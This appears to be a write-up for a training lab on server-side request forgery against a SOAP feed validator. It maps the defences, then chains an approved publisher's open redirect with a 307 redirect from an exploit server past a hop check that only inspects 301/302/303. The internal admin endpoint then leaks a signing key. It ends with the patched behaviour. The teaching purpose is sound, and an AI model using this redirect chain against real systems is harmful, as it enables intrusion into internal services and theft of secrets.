# SOAP-VH-03 · Every hop checked, almost

**Account:** `maya.chen` (API key from **Settings → API keys**) · **WSDL:** `/soap/FeedService?wsdl`

SOAP requests authenticate with a WS-Security UsernameToken: your username and your API key as a PasswordText.

## 1. Map the defences

```xml
<f:ValidateFeed xmlns:f="urn:nexalink:feeds"><f:FeedUrl>http://www.northwind-news.example/feed.xml</f:FeedUrl>
</f:ValidateFeed>
```

answers `Valid true`, `Title Northwind News`, `Items 6`, `Redirects 0`. Then:

* `http://admin.nexalink.internal/syndication/key` → `Client.NotApproved`: the first address must be an approved
  publisher's (Northwind News, Harbor Weekly). Parser tricks on the first URL do not help: the check reads the URL
  exactly as the client will.
* `http://www.northwind-news.example/out?url=http://admin.nexalink.internal/syndication/key` → `Client.Redirect`:
  *Redirect 1 goes to an address that isn't allowed.* Redirects are checked before they are followed.
* `http://www.northwind-news.example/out?url=http://exploit.oast.test/` → `Client.NotAFeed`: *Not a valid feed after
  1 redirect.* A redirect to a public address is followed, and the fault counts the hops.

## 2. Find what the hop check knows

Northwind's `/out` answers `302`. Put a page on your exploit server that redirects with another code, chain it
behind `/out`, and watch the fault's redirect count. With `302` or `303` on the second hop to an internal address the
fault is *Redirect 2 goes to an address that isn't allowed.* With `307` (or `308`) it is not: the check runs on
301, 302 and 303 only, while requests follows 307 and 308 as well.

## 3. The chain

On the **Exploit server** page create `/hop` with status `307`, header
`Location: http://admin.nexalink.internal/syndication/key` and an empty body. Then:

```xml
<f:ValidateFeed xmlns:f="urn:nexalink:feeds">
  <f:FeedUrl>http://www.northwind-news.example/out?url=http://exploit.oast.test/hop</f:FeedUrl>
</f:ValidateFeed>
```

Hop 1 (302 to the exploit server) is checked and allowed; hop 2 (307 to the Ops Console) is never checked. The fault
is `Client.NotAFeed`: *Not a valid feed after 2 redirects. The server returned: … Syndication signing key: <key> …*.
The dashboard marks the lab solved.

`solution.py` in this folder does all of it: `python3 solution.py --password <password>`.

## 4. What the patched build does

The patched build follows every 3xx itself with `safe_fetch` and checks each new address like the first (R6), so the
307 hop resolves to a private address and is refused: *We couldn't fetch that URL.* (`Client.Unreachable`), blocked on
the dashboard. Approved feeds validate as before.
